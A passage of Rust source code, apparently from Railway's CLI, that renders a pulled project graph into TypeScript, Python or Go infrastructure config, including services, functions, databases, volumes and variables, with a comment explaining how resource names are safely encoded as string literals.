                    .map(|value| code_value(value, lang))
                    .unwrap_or_default();
                let expr = if config.is_empty() {
                    call_helper(lang, helper, &[ts_string(&resource.name)])
                } else {
                    call_helper(lang, helper, &[ts_string(&resource.name), config])
                };
                out.push_str(&assign_stmt(lang, &var_name, &expr));
            }
            _ => {}
        }
    }

    for resource in graph
        .resources
        .iter()
        .filter(|resource| resource.r#type == "group")
    {
        let var_name =
            unique_resource_ident(&resource.name, &resource.r#type, &import_names, &names);
        let children = graph
            .resources
            .iter()
            .filter(|candidate| candidate.group_id.as_deref() == Some(resource.name.as_str()))
            .filter_map(|candidate| {
                let key = candidate
                    .address
                    .as_deref()
                    .unwrap_or(&candidate.name)
                    .to_string();
                resource_names.get(&key).cloned()
            })
            .collect::<Vec<_>>();
        let expr = if children.is_empty() {
            call_helper(lang, "group", &[ts_string(&resource.name)])
        } else {
            call_helper(
                lang,
                "group",
                &[ts_string(&resource.name), list_literal(lang, &children)],
            )
        };
        out.push_str(&assign_stmt(lang, &var_name, &expr));
        group_names.insert(resource.name.clone(), var_name.clone());
        names.push(var_name);
    }

    let top_level_names = graph
        .resources
        .iter()
        .filter(|resource| resource.r#type != "group" && resource.group_id.is_none())
        .filter_map(|resource| {
            let key = resource
                .address
                .as_deref()
                .unwrap_or(&resource.name)
                .to_string();
            resource_names.get(&key).cloned()
        })
        .chain(
            graph
                .resources
                .iter()
                .filter(|resource| resource.r#type == "group")
                .filter_map(|resource| group_names.get(&resource.name).cloned()),
        )
        .collect::<Vec<_>>();

    let project_name = graph
        .project
        .as_ref()
        .map(|project| project.name.as_str())
        .unwrap_or("imported-project");
    out.push_str(&render_project_return(
        lang,
        project_name,
        &top_level_names,
        Some(variables_managed),
        project_id,
    ));
    out
}

fn render_preamble(lang: AuthoringLang, imports: &[&str]) -> String {
    match lang {
        AuthoringLang::TypeScript => format!(
            "import {{ {} }} from \"railway/iac\";\n\nexport default defineRailway(() => {{\n",
            imports.join(", ")
        ),
        AuthoringLang::Python => format!(
            "from railway_sdk import {}\n\n\n@define_railway\ndef main(ctx=None):\n",
            imports
                .iter()
                .map(|name| match *name {
                    "defineRailway" => "define_railway",
                    other => other,
                })
                .collect::<Vec<_>>()
                .join(", ")
        ),
        AuthoringLang::Go => {
            "package main\n\nimport \"github.com/railwayapp/railway-go-sdk\"\n\nfunc Railway(ctx railway.Context) railway.Project {\n  ctx = railway.NewContext(ctx)\n"
                .to_string()
        }
    }
}

fn assign_stmt(lang: AuthoringLang, ident: &str, expr: &str) -> String {
    match lang {
        AuthoringLang::TypeScript => format!("  const {ident} = {expr};\n"),
        AuthoringLang::Python => format!("    {ident} = {expr}\n"),
        AuthoringLang::Go => format!("  {ident} := {expr}\n"),
    }
}

fn call_helper(lang: AuthoringLang, helper: &str, args: &[String]) -> String {
    format!("{}({})", lang.helper(helper), args.join(", "))
}

fn list_literal(lang: AuthoringLang, items: &[String]) -> String {
    match lang {
        AuthoringLang::Go => format!("[]any{{{}}}", items.join(", ")),
        _ => format!("[{}]", items.join(", ")),
    }
}

fn region_arg(lang: AuthoringLang, region: &str) -> String {
    match lang {
        AuthoringLang::TypeScript => format!("{{ region: {:?} }}", region),
        AuthoringLang::Python => format!("region={:?}", region),
        AuthoringLang::Go => format!("map[string]any{{\"region\": {:?}}}", region),
    }
}

fn service_call(lang: AuthoringLang, name: &str, body: &str) -> String {
    service_call_with(lang, "service", name, body)
}

/// `helper` is `service` or `fn`; both take the same config shape.
fn service_call_with(lang: AuthoringLang, helper: &str, name: &str, body: &str) -> String {
    if body.is_empty() {
        return match lang {
            AuthoringLang::Go => format!("{}({name}, nil)", lang.helper(helper)),
            _ => call_helper(lang, helper, &[name.to_string()]),
        };
    }
    match lang {
        AuthoringLang::TypeScript => format!("{helper}({name}, {body})"),
        AuthoringLang::Python => format!("{helper}(\n        {name},\n{body}\n    )"),
        AuthoringLang::Go => format!(
            "{}({name}, railway.ServiceConfig{{\n{body}\n  }})",
            lang.helper(helper)
        ),
    }
}

fn render_project_return(
    lang: AuthoringLang,
    project_name: &str,
    resources: &[String],
    variables_managed: Option<bool>,
    project_id: Option<&str>,
) -> String {
    let name = ts_string(project_name);
    let list = list_literal(lang, resources);
    let id = project_id.map(ts_string);
    let Some(managed) = variables_managed else {
        return match lang {
            AuthoringLang::TypeScript => {
                let id_line = id
                    .as_ref()
                    .map(|id| format!("\n    id: {id},"))
                    .unwrap_or_default();
                format!(
                    "\n  return project({name}, {{{id_line}\n    resources: {list},\n  }});\n}});\n"
                )
            }
            AuthoringLang::Python => {
                let id_arg = id
                    .as_ref()
                    .map(|id| format!(", id={id}"))
                    .unwrap_or_default();
                format!("    return project({name}{id_arg}, resources={list})\n")
            }
            AuthoringLang::Go => {
                if let Some(id) = &id {
                    format!("  return railway.ProjectPinned({name}, {id}, {list})\n}}\n")
                } else {
                    format!("  return {}({name}, {list})\n}}\n", lang.helper("project"))
                }
            }
        };
    };
    let ts_bool = if managed { "true" } else { "false" };
    let py_bool = if managed { "True" } else { "False" };
    let go_bool = if managed { "true" } else { "false" };
    match lang {
        AuthoringLang::TypeScript => {
            let id_line = id
                .as_ref()
                .map(|id| format!("\n    id: {id},"))
                .unwrap_or_default();
            format!(
                "\n  return project({name}, {{{id_line}\n    variables: {{ managed: {ts_bool} }},\n    resources: {list},\n  }});\n}});\n"
            )
        }
        AuthoringLang::Python => {
            let id_arg = id
                .as_ref()
                .map(|id| format!(", id={id}"))
                .unwrap_or_default();
            format!(
                "    return project({name}{id_arg}, variables={{\"managed\": {py_bool}}}, resources={list})\n"
            )
        }
        AuthoringLang::Go => format!(
            "  return {}({name}, {list}, railway.ProjectConfig{{\n    Variables: &railway.VariablesPolicy{{Managed: {go_bool}}},\n  }})\n}}\n",
            lang.helper("project")
        ),
    }
}

fn has_preserved_variables(resource: &runner::DesiredResource) -> bool {
    resource
        .variables
        .as_ref()
        .map(|variables| {
            variables
                .values()
                .any(|value| value.get("type").and_then(|value| value.as_str()) == Some("preserve"))
        })
        .unwrap_or(false)
}

fn shared_github_sources(
    graph: &runner::DesiredGraph,
) -> std::collections::BTreeMap<String, serde_json::Value> {
    let mut sources = std::collections::BTreeMap::<String, (usize, serde_json::Value)>::new();
    for resource in &graph.resources {
        if resource.r#type != "service" {
            continue;
        }
        let Some(source) = resource.source.as_ref() else {
            continue;
        };
        if source
            .get("repo")
            .and_then(|value| value.as_str())
            .is_none()
        {
            continue;
        }
        // Source aliases are safe only when the complete source configuration is
        // identical. Grouping by repository alone loses branch and auto-update intent.
        let key = serde_json::to_string(source).unwrap_or_default();
        let entry = sources.entry(key).or_insert_with(|| (0, source.clone()));
        entry.0 += 1;
    }

    let reserved = std::collections::HashSet::from([
        "defineRailway",
        "project",
        "service",
        "github",
        "image",
        "bucket",
        "volume",
    ]);
    let mut used = Vec::new();
    sources
        .into_values()
        .filter(|(count, _)| *count > 1)
        .filter_map(|(_, source)| {
            let repo = source.get("repo")?.as_str()?;
            let repo_name = repo.rsplit('/').next().unwrap_or(repo);
            let alias = unique_resource_ident(repo_name, "source", &reserved, &used);
            used.push(alias.clone());
            Some((alias, source))
        })
        .collect()
}

fn render_service_body(
    resource: &runner::DesiredResource,
    source_aliases: &std::collections::BTreeMap<String, serde_json::Value>,
    resource_names: &std::collections::HashMap<String, String>,
    preserve_variables: bool,
    lang: AuthoringLang,
) -> String {
    render_service_body_following(
        resource,
        source_aliases,
        resource_names,
        preserve_variables,
        lang,
        None,
    )
}

fn render_service_body_following(
    resource: &runner::DesiredResource,
    source_aliases: &std::collections::BTreeMap<String, serde_json::Value>,
    resource_names: &std::collections::HashMap<String, String>,
    preserve_variables: bool,
    lang: AuthoringLang,
    pr_repo: Option<&str>,
) -> String {
    let mut lines = Vec::new();
    if let Some(source) = &resource.source {
        if source
            .get("repo")
            .and_then(|value| value.as_str())
            .is_some()
        {
            let alias = source_aliases
                .iter()
                .find_map(|(alias, shared_source)| (shared_source == source).then_some(alias));
            let value = alias.cloned().unwrap_or_else(|| {
                render_source_following(source, lang, omit_pulled_branch(source, pr_repo))
            });
            lines.push(lang.config_field("source", &value));
        } else if source
            .get("image")
            .and_then(|value| value.as_str())
            .is_some()
        {
            lines.push(lang.config_field("source", &render_source_following(source, lang, false)));
        }
    }
    render_build(resource.build.as_ref(), lang, &mut lines);
    render_deploy(
        resource.deploy.as_ref(),
        resource.source.as_ref(),
        lang,
        &mut lines,
    );
    render_networking(resource.networking.as_ref(), lang, &mut lines);
    render_tracing(resource.tracing.as_ref(), lang, &mut lines);
    render_cdn(resource.cdn.as_ref(), lang, &mut lines);
    render_volume_attachments(
        resource.volume_attachments.as_ref(),
        resource_names,
        lang,
        &mut lines,
    );
    render_variables(
        resource.variables.as_ref(),
        resource_names,
        lang,
        &mut lines,
        preserve_variables,
    );
    if lines.is_empty() {
        return String::new();
    }
    match lang {
        AuthoringLang::TypeScript => format!("{{\n{}\n  }}", lines.join("\n")),
        AuthoringLang::Python | AuthoringLang::Go => lines.join("\n"),
    }
}

/// Where `config pull` keeps a function's source, relative to the config file.
const FUNCTIONS_DIR: &str = "functions";

/// A function's decoded source and the file `config pull` writes it to.
#[derive(Debug, Clone, PartialEq)]
struct FunctionSourceFile {
    /// `functions/<name>.ts`, the `codeFile` the generated config references.
    relative_path: String,
    code: String,
}

fn is_function_resource(resource: &runner::DesiredResource) -> bool {
    if resource.r#type != "service" {
        return false;
    }
    resource.kind.as_deref() == Some("function")
        || resource
            .source
            .as_ref()
            .and_then(|source| source.get("image"))
            .and_then(|image| image.as_str())
            .is_some_and(crate::iac::functions::is_function_image)
}

/// Functions whose start command decodes to source, keyed by resource
/// address. A function whose command does not decode stays a plain
/// `service()` with the raw `start`, so nothing is silently lost.
fn function_source_files(
    graph: &runner::DesiredGraph,
) -> std::collections::BTreeMap<String, FunctionSourceFile> {
    let mut used = std::collections::HashSet::new();
    let mut files = std::collections::BTreeMap::new();
    for resource in &graph.resources {
        if !is_function_resource(resource) {
            continue;
        }
        let Some(code) = resource
            .deploy
            .as_ref()
            .and_then(crate::iac::functions::function_code_of)
        else {
            continue;
        };
        // Dedup case-insensitively: macOS and Windows file systems would
        // otherwise fold `Hello.ts` and `hello.ts` into one file.
        let stem = function_file_stem(&resource.name);
        let mut file_name = format!("{stem}.ts");
        let mut counter = 2;
        while !used.insert(file_name.to_lowercase()) {
            file_name = format!("{stem}-{counter}.ts");
            counter += 1;
        }
        let key = resource
            .address
            .as_deref()
            .unwrap_or(&resource.name)
            .to_string();
        files.insert(
            key,
            FunctionSourceFile {
                relative_path: format!("{FUNCTIONS_DIR}/{file_name}"),
                code,
            },
        );
    }
    files
}

/// Service names are free text; the file name keeps letters, digits, `-`,
/// `_` and `.`, and never starts with a dot.
fn function_file_stem(name: &str) -> String {
    let mut stem: String = name
        .trim()
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.') {
                c
            } else {
                '-'
            }
        })
        .collect();
    stem = stem.trim_start_matches(['.', '-', '_']).to_string();
    if stem.is_empty() {
        stem = "function".to_string();
    }
    stem
}

/// The `fn()` body: the code file first, then the live runtime image so the
/// next plan does not re-pin the SDK's default tag, then everything
/// `service()` would render except the encoded start command, which the SDK
/// derives from the file.
///
/// The TypeScript and Go SDKs take `codeFile` and an explicit `source`; the
/// Python SDK takes `code_file` and `runtime="bun:<tag>"` (it rejects `source`
/// next to `code_file`).
fn render_function_body(
    resource: &runner::DesiredResource,
    code_file: &str,
    resource_names: &std::collections::HashMap<String, String>,
    preserve_variables: bool,
    lang: AuthoringLang,
) -> String {
    let code_file_key = match lang {
        AuthoringLang::Python => "code_file",
        AuthoringLang::TypeScript | AuthoringLang::Go => "codeFile",
    };
    let mut lines = vec![lang.config_field(code_file_key, &ts_string(code_file))];
    if let Some(source) = resource
        .source
        .as_ref()
        .filter(|source| is_image_source(Some(source)))
    {
        match lang {
            AuthoringLang::Python => {
                if let Some(runtime) = source
                    .get("image")
                    .and_then(|image| image.as_str())
                    .and_then(python_function_runtime)
                {
                    lines.push(lang.config_field("runtime", &ts_string(&runtime)));
                }
            }
            AuthoringLang::TypeScript | AuthoringLang::Go => {
                lines.push(
                    lang.config_field("source", &render_source_following(source, lang, false)),
                );
            }
        }
    }
    render_build(resource.build.as_ref(), lang, &mut lines);
    let deploy = resource.deploy.as_ref().map(|deploy| {
        let mut copy = deploy.clone();
        if let Some(obj) = copy.as_object_mut() {
            obj.remove("startCommand");
        }
        copy
    });
    render_deploy(deploy.as_ref(), resource.source.as_ref(), lang, &mut lines);
    render_networking(resource.networking.as_ref(), lang, &mut lines);
    render_tracing(resource.tracing.as_ref(), lang, &mut lines);
    render_cdn(resource.cdn.as_ref(), lang, &mut lines);
    render_volume_attachments(
        resource.volume_attachments.as_ref(),
        resource_names,
        lang,
        &mut lines,
    );
    render_variables(
        resource.variables.as_ref(),
        resource_names,
        lang,
        &mut lines,
        preserve_variables,
    );
    match lang {
        AuthoringLang::TypeScript => format!("{{\n{}\n  }}", lines.join("\n")),
        AuthoringLang::Python | AuthoringLang::Go => lines.join("\n"),
    }
}

/// The Python SDK's `runtime` for a live function image: `bun:1.2.16` for
/// `ghcr.io/railwayapp/function-bun:1.2.16`. Images outside the
/// `function-<runtime>` family are left to the SDK default.
fn python_function_runtime(image: &str) -> Option<String> {
    let runtime = image.strip_prefix("ghcr.io/railwayapp/function-")?;
    (!runtime.is_empty() && !runtime.starts_with(':')).then(|| runtime.to_string())
}

fn render_source(source: &serde_json::Value, lang: AuthoringLang) -> String {
    render_source_following(source, lang, false)
}

fn omit_pulled_branch(source: &serde_json::Value, pr_repo: Option<&str>) -> bool {
    let Some(pr_repo) = pr_repo else {
        return false;
    };
    source
        .get("repo")
        .and_then(|value| value.as_str())
        .is_some_and(|repo| repo.eq_ignore_ascii_case(pr_repo))
}

fn render_source_following(
    source: &serde_json::Value,
    lang: AuthoringLang,
    omit_branch: bool,
) -> String {
    let (helper, identifier) =
        if let Some(repo) = source.get("repo").and_then(|value| value.as_str()) {
            ("github", repo)
        } else if let Some(image) = source.get("image").and_then(|value| value.as_str()) {
            ("image", image)
        } else {
            return code_value(source, lang);
        };

    let mut options = source.as_object().cloned().unwrap_or_default();
    options.remove("type");
    options.remove("repo");
    options.remove("image");
    if helper != "image" || !supports_image_auto_updates(identifier) {
        options.remove("autoUpdates");
    }
    if omit_branch {
        options.remove("branch");
    }
    if options
        .get("rootDirectory")
        .and_then(|value| value.as_str())
        == Some("")
    {
        options.remove("rootDirectory");
    }

    let helper = lang.helper(helper);
    if options.is_empty() {
        format!("{helper}({identifier:?})")
    } else if lang == AuthoringLang::Python {
        format!(
            "{helper}({identifier:?}, **{})",
            code_value(&serde_json::Value::Object(options), lang)
        )
    } else {
        format!(
            "{helper}({identifier:?}, {})",
            code_value(&serde_json::Value::Object(options), lang)
        )
    }
}

fn supports_image_auto_updates(image: &str) -> bool {
    let normalized = image.trim().to_ascii_lowercase();
    if normalized.is_empty() {
        return false;
    }
    if !normalized.contains('/') {
        return true;
    }
    let registry = normalized.split('/').next().unwrap_or_default();
    (!registry.contains('.') && !registry.contains(':') && registry != "localhost")
        || registry == "docker.io"
        || registry == "ghcr.io"
}

fn database_region(deploy: Option<&serde_json::Value>) -> Option<&str> {
    let regions = deploy?.get("multiRegionConfig")?.as_object()?;
    if regions.len() != 1 {
        return None;
    }
    regions.keys().next().map(String::as_str)
}

fn render_database_deploy_overrides(
    deploy: Option<&serde_json::Value>,
    var_name: &str,
    lang: AuthoringLang,
    out: &mut String,
) {
    let Some(deploy) = deploy.and_then(|value| value.as_object()) else {
        return;
    };
    let overrides = ["startCommand", "limitOverride", "multiRegionConfig"]
        .into_iter()
        .filter_map(|key| {
            deploy
                .get(key)
                .cloned()
                .map(|value| (key.to_string(), value))
        })
        .collect::<serde_json::Map<_, _>>();
    if overrides.is_empty() {
        return;
    }
    let value = serde_json::Value::Object(overrides);
    match lang {
        AuthoringLang::TypeScript => {
            out.push_str(&format!("  {var_name}.deploy = {};\n", ts_value(&value)))
        }
        // Assignment, not a comment: a comment is dropped on the next plan
        // and the limits disappear. with_fields is the Python helper that
        // keeps the node.
        AuthoringLang::Python => out.push_str(&format!(
            "    {var_name} = {var_name}.with_fields(deploy={})\n",
            code_value(&value, lang)
        )),
        AuthoringLang::Go => out.push_str(&format!(
            "  // deploy overrides: {}\n",
            code_value(&value, lang)
        )),
    }
}

fn render_database_variable_overrides(
    resource: &runner::DesiredResource,
    var_name: &str,
    lang: AuthoringLang,
    preserve_variables: bool,
    out: &mut String,
) {
    let Some(variables) = resource.variables.as_ref() else {
        return;
    };
    if variables.is_empty() {
        return;
    }
    let mut entries = variables.iter().collect::<Vec<_>>();
    entries.sort_by(|(left, _), (right, _)| left.cmp(right));
    let pairs = entries
        .into_iter()
        .filter_map(|(key, value)| {
            let rendered = if value.get("type").and_then(|value| value.as_str()) == Some("preserve")
            {
                preserve_variables.then(|| format!("{}()", lang.helper("preserve")))?
            } else {
                let literal = value
                    .get("value")
                    .and_then(|value| value.as_str())
                    .map(|literal| ts_string(literal))?;
                // `variables` on a TypeScript node holds graph values, so a
                // literal is spelled out. `env` there is the read-only
                // reference accessor (`db.env.DATABASE_URL`).
                if lang == AuthoringLang::TypeScript {
                    format!("{{ type: \"literal\", value: {literal} }}")
                } else {
                    literal
                }
            };
            Some((key, rendered))
        })
        .collect::<Vec<_>>();
    if pairs.is_empty() {
        return;
    }
    match lang {
        AuthoringLang::TypeScript => {
            let inner = pairs
                .iter()
                .map(|(key, value)| format!("    {key}: {value},"))
                .collect::<Vec<_>>()
                .join("\n");
            out.push_str(&format!("  {var_name}.variables = {{\n{inner}\n  }};\n"));
        }
        AuthoringLang::Python => {
            let inner = pairs
                .iter()
                .map(|(key, value)| format!("        {key:?}: {value},"))
                .collect::<Vec<_>>()
                .join("\n");
            out.push_str(&format!(
                "    {var_name} = {var_name}.with_fields(variables={{\n{inner}\n    }})\n"
            ));
        }
        AuthoringLang::Go => {
            let inner = pairs
                .iter()
                .map(|(key, value)| format!("{key:?}: {value}"))
                .collect::<Vec<_>>()
                .join(", ");
            out.push_str(&format!("  // pitr variables: map[string]any{{{inner}}}\n"));
        }
    }
}

/// A database's public exposure is authored on the helper result, e.g.
/// `db.networking = { tcpProxies: { "5432": {} } }`, so a pulled file keeps the
/// proxy it found and a plan sees the drift when one appears or disappears.
/// Service domains are platform-generated and stay out of the file.
fn render_database_networking_overrides(
    networking: Option<&serde_json::Value>,
    var_name: &str,
    lang: AuthoringLang,
    out: &mut String,
) {
    let Some(networking) = networking.and_then(|value| value.as_object()) else {
        return;
    };
    let mut overrides = networking.clone();
    overrides.remove("serviceDomains");
    overrides.retain(|_, value| !value.as_object().is_some_and(|map| map.is_empty()));
    if overrides.is_empty() {
        return;
    }
    let value = serde_json::Value::Object(overrides);
    match lang {
        AuthoringLang::TypeScript => out.push_str(&format!(
            "  {var_name}.networking = {};\n",
            ts_value(&value)
        )),
        AuthoringLang::Python => out.push_str(&format!(
            "    # networking overrides: {}\n",
            code_value(&value, lang)
        )),
        AuthoringLang::Go => out.push_str(&format!(
            "  // networking overrides: {}\n",
            code_value(&value, lang)
        )),
    }
}

fn render_volume_attachments(
    attachments: Option<&serde_json::Map<String, serde_json::Value>>,
    resource_names: &std::collections::HashMap<String, String>,
    lang: AuthoringLang,
    lines: &mut Vec<String>,
) {
    let Some(attachments) = attachments else {
        return;
    };
    let mut rendered = attachments
        .values()
        .filter_map(|attachment| {
            let volume = attachment.get("volume").and_then(|value| value.as_str())?;
            let mount_path = attachment
                .get("mountPath")
                .and_then(|value| value.as_str())?;
            let volume_var = resource_names.get(volume)?;
            let schedules = attachment
                .get("backupSchedules")
                .filter(|value| !value.is_null());
            Some((
                mount_path.to_string(),
                volume_var.clone(),
                schedules.cloned(),
            ))
        })
        .collect::<Vec<_>>();
    rendered.sort_by(|left, right| left.0.cmp(&right.0));
    if rendered.is_empty() {
        return;
    }
    let inner = rendered
        .iter()
        .map(|(path, var, schedules)| {
            if let Some(schedules) = schedules {
                let schedules = code_value(schedules, lang);
                match lang {
                    AuthoringLang::TypeScript => {
                        format!("{:?}: {{ ...{var}, backupSchedules: {schedules} }}", path)
                    }
                    // volume() is an object, not a mapping. Spreading it crashes.
                    AuthoringLang::Python | AuthoringLang::Go => format!("{:?}: {var}", path),
                }
            } else {
                format!("{:?}: {var}", path)
            }
        })
        .collect::<Vec<_>>()
        .join(", ");
    let value = match lang {
        AuthoringLang::Go => format!("map[string]any{{{inner}}}"),
        _ => format!("{{ {inner} }}"),
    };
    lines.push(lang.config_field("volumeMounts", &value));
}

fn render_variables(
    vars: Option<&serde_json::Map<String, serde_json::Value>>,
    resource_names: &std::collections::HashMap<String, String>,
    lang: AuthoringLang,
    lines: &mut Vec<String>,
    preserve_variables: bool,
) {
    let Some(vars) = vars else {
        return;
    };
    let mut entries = vars.iter().collect::<Vec<_>>();
    entries.sort_by(|(left, _), (right, _)| left.cmp(right));
    let rendered = entries
        .into_iter()
        .filter_map(|(key, value)| {
            let rendered_value =
                if value.get("type").and_then(|value| value.as_str()) == Some("preserve") {
                    preserve_variables.then(|| format!("{}()", lang.helper("preserve")))?
                } else if let Some(literal) = value.get("value").and_then(|value| value.as_str()) {
                    format!("{:?}", literal)
                } else if let (Some(resource), Some(output)) = (
                    value.get("resource").and_then(|value| value.as_str()),
                    value.get("output").and_then(|value| value.as_str()),
                ) {
                    if let Some(var) = resource_names.get(resource) {
                        env_ref(lang, var, output)
                    } else {
                        let name = resource.split('.').skip(1).collect::<Vec<_>>().join(".");
                        match lang {
                            AuthoringLang::TypeScript => {
                                format!("/* {}.{} */ \"${{{{{}}}}}\"", name, output, output)
                            }
                            AuthoringLang::Python => format!("\"${{{{{}}}}}\"", output),
                            AuthoringLang::Go => format!("\"${{{{{}}}}}\"", output),
                        }
                    }
                } else {
                    return None;
                };
            Some(object_entry(lang, key, &rendered_value))
        })
        .collect::<Vec<_>>();

    if rendered.is_empty() {
        return;
    }
    let inner = rendered.join(", ");
    let value = match lang {
        AuthoringLang::Go => format!("map[string]any{{{inner}}}"),
        _ => format!("{{ {inner} }}"),
    };
    lines.push(lang.config_field("env", &value));
}

fn env_ref(lang: AuthoringLang, var: &str, output: &str) -> String {
    match lang {
        AuthoringLang::TypeScript => format!("{var}.env.{output}"),
        AuthoringLang::Python => {
            if is_ident(output) {
                format!("{var}.env.{output}")
            } else {
                format!("{var}.env[{output:?}]")
            }
        }
        AuthoringLang::Go => format!("{var}.Env({output:?})"),
    }
}

fn object_entry(lang: AuthoringLang, key: &str, value: &str) -> String {
    match lang {
        AuthoringLang::TypeScript => format!("{}: {value}", ts_key(key)),
        AuthoringLang::Python => format!("{:?}: {value}", key),
        AuthoringLang::Go => format!("{:?}: {value}", key),
    }
}

fn render_build(build: Option<&serde_json::Value>, lang: AuthoringLang, lines: &mut Vec<String>) {
    let Some(build) = build else {
        return;
    };
    if let Some(object) = build.as_object() {
        let non_default_keys = object
            .iter()
            .filter(|(key, value)| {
                !matches!((key.as_str(), value),
                    ("buildEnvironment", serde_json::Value::String(environment)) if environment == "V3"
                )
            })
            .map(|(key, _)| key.as_str())
            .collect::<Vec<_>>();
        if non_default_keys.is_empty() {
            return;
        }
        if non_default_keys == ["buildCommand"] {
            if let Some(command) = build.get("buildCommand").and_then(|value| value.as_str()) {
                lines.push(lang.config_field("build", &format!("{:?}", command)));
                return;
            }
        }
    }
    if !is_empty_object(build) {
        lines.push(lang.config_field("build", &code_value(build, lang)));
    }
}

fn render_deploy(
    deploy: Option<&serde_json::Value>,
    source: Option<&serde_json::Value>,
    lang: AuthoringLang,
    lines: &mut Vec<String>,
) {
    let Some(deploy) = deploy.and_then(|value| value.as_object()) else {
        return;
    };
    let mut remaining = deploy.clone();

    if let Some(start) = remaining
        .remove("startCommand")
        .and_then(|value| value.as_str().map(ToOwned::to_owned))
    {
        lines.push(lang.config_field("start", &format!("{:?}", start)));
    }
    if let Some(healthcheck) = remaining
        .remove("healthcheckPath")
        .and_then(|value| value.as_str().map(ToOwned::to_owned))
    {
        lines.push(lang.config_field("healthcheck", &format!("{:?}", healthcheck)));
    }
    if let Some(timeout) = remaining.remove("healthcheckTimeout") {
        lines.push(lang.config_field("healthcheckTimeout", &code_value(&timeout, lang)));
    }
    if let Some(pre) = remaining.remove("preDeployCommand") {
        if !pre.is_null() {
            let rendered = match &pre {
                serde_json::Value::Array(items) if items.len() == 1 && items[0].is_string() => {
                    format!("{:?}", items[0].as_str().unwrap_or_default())
                }
                serde_json::Value::String(command) => format!("{:?}", command),
                other => code_value(other, lang),
            };
            lines.push(lang.config_field("preDeploy", &rendered));
        }
    }
    if let Some(regions) = remaining.remove("multiRegionConfig") {
        lines.push(lang.config_field("replicas", &render_replicas(&regions, lang)));
    }

    if !is_image_source(source) {
        remaining.remove("registryCredentials");
    }

    if remaining
        .get("ipv6EgressEnabled")
        .and_then(|value| value.as_bool())
        == Some(false)
    {
        remaining.remove("ipv6EgressEnabled");
    }
    if remaining.get("runtime").and_then(|value| value.as_str()) == Some("V2") {
        remaining.remove("runtime");
    }
    if remaining
        .get("useLegacyStacker")
        .and_then(|value| value.as_bool())
        == Some(false)
    {
        remaining.remove("useLegacyStacker");
    }

    if !remaining.is_empty() {
        lines.push(lang.config_field(
            "deploy",
            &code_value(&serde_json::Value::Object(remaining), lang),
        ));
    }
}

/// Only the switches that are on: Railway serialises an untraced service
/// without a `tracing` block, and a plan treats a false switch as absent.
fn render_tracing(
    tracing: Option<&serde_json::Value>,
    lang: AuthoringLang,
    lines: &mut Vec<String>,
) {
    let Some(tracing) = tracing.and_then(|value| value.as_object()) else {
        return;
    };
    let on: serde_json::Map<String, serde_json::Value> = tracing
        .iter()
        .filter(|(_, value)| value.as_bool() == Some(true))
        .map(|(key, value)| (key.clone(), value.clone()))
        .collect();
    if on.is_empty() {
        return;
    }
    lines.push(lang.config_field("tracing", &code_value(&serde_json::Value::Object(on), lang)));
}

/// Only while caching is on, and only the knobs that differ from the edge
/// defaults: Railway serialises an uncached service without a `cdn` block, and
/// a plan treats a default knob as absent.
fn render_cdn(cdn: Option<&serde_json::Value>, lang: AuthoringLang, lines: &mut Vec<String>) {
    let Some(cdn) = cdn else {
        return;
    };
    let cdn = crate::iac::normalize_cdn(cdn);
    if cdn.is_null() {
        return;
    }
    lines.push(lang.config_field("cdn", &code_value(&cdn, lang)));
}

fn is_image_source(source: Option<&serde_json::Value>) -> bool {
    source
        .and_then(|value| value.get("image"))
        .and_then(|value| value.as_str())
        .is_some()
}

fn render_replicas(value: &serde_json::Value, lang: AuthoringLang) -> String {
    // A single-region map is still placement intent. Flattening it to a number
    // makes pull lossy and relies on a later plan remembering remote state.
    render_regions(value, lang)
}

fn render_regions(value: &serde_json::Value, lang: AuthoringLang) -> String {
    let Some(regions) = value.as_object() else {
        return code_value(value, lang);
    };
    let rendered = regions
        .iter()
        .map(|(region, config)| {
            let replicas = config.get("numReplicas").and_then(|value| value.as_u64());
            let stacker = config
                .get("stackerAssignment")
                .and_then(|value| value.as_str());
            let value = match (replicas, stacker) {
                (Some(replicas), None) => replicas.to_string(),
                _ => match lang {
                    AuthoringLang::Go => {
                        let mut parts = Vec::new();
                        if let Some(replicas) = replicas {
                            parts.push(format!("\"count\": {replicas}"));
                        }
                        if let Some(stacker) = stacker {
                            parts.push(format!("\"stacker\": {:?}", stacker));
                        }
                        format!("map[string]any{{{}}}", parts.join(", "))
                    }
                    _ => {
                        let mut parts = Vec::new();
                        if let Some(replicas) = replicas {
                            parts.push(format!("count: {replicas}"));
                        }
                        if let Some(stacker) = stacker {
                            parts.push(format!("stacker: {:?}", stacker));
                        }
                        format!("{{ {} }}", parts.join(", "))
                    }
                },
            };
            format!("{:?}: {value}", region)
        })
        .collect::<Vec<_>>()
        .join(", ");
    match lang {
        AuthoringLang::Go => format!("map[string]any{{{rendered}}}"),
        _ => format!("{{ {rendered} }}"),
    }
}

fn render_networking(
    networking: Option<&serde_json::Value>,
    lang: AuthoringLang,
    lines: &mut Vec<String>,
) {
    let Some(networking) = networking.and_then(|value| value.as_object()) else {
        return;
    };
    let mut remaining = networking.clone();

    remaining.remove("serviceDomains");

    if let Some(custom_domains) = remaining.remove("customDomains") {
        if let Some(domains) = custom_domains
            .as_object()
            .filter(|domains| !domains.is_empty())
        {
            let rendered = domains
                .iter()
                .map(|(domain, config)| {
                    let port = config.get("port").and_then(|value| value.as_u64());
                    match port {
                        Some(8080) | None => format!("{:?}", domain),
                        Some(port) => match lang {
                            AuthoringLang::Go => format!(
                                "map[string]any{{\"domain\": {:?}, \"port\": {port}}}",
                                domain
                            ),
                            AuthoringLang::Python => {
                                format!("{{ \"domain\": {:?}, \"port\": {port} }}", domain)
                            }
                            AuthoringLang::TypeScript => {
                                format!("{{ domain: {:?}, port: {port} }}", domain)
                            }
                        },
                    }
                })
                .collect::<Vec<_>>();
            lines.push(lang.config_field("domains", &list_literal(lang, &rendered)));
        }
    }

    if !remaining.is_empty() {
        lines.push(lang.config_field(
            "networking",
            &code_value(&serde_json::Value::Object(remaining), lang),
        ));
    }
}

fn is_empty_object(value: &serde_json::Value) -> bool {
    value.as_object().is_some_and(|object| object.is_empty())
}

/// Render an untrusted string as a TypeScript string literal.
///
/// Resource names come from shared project state that any collaborator can
/// write, and this output is imported and evaluated by the runner on the next
/// `config plan`. Interpolating a name between literal quotes lets a name
/// containing `");` close the call and append statements. JSON string syntax is
/// a subset of TypeScript's, so serialising the name is a context-correct
/// encode rather than a filter.
fn ts_string(value: &str) -> String {
    serde_json::to_string(value).unwrap_or_else(|_| format!("{value:?}"))
}

#[cfg(test)]
mod resource_name_encoding_tests {
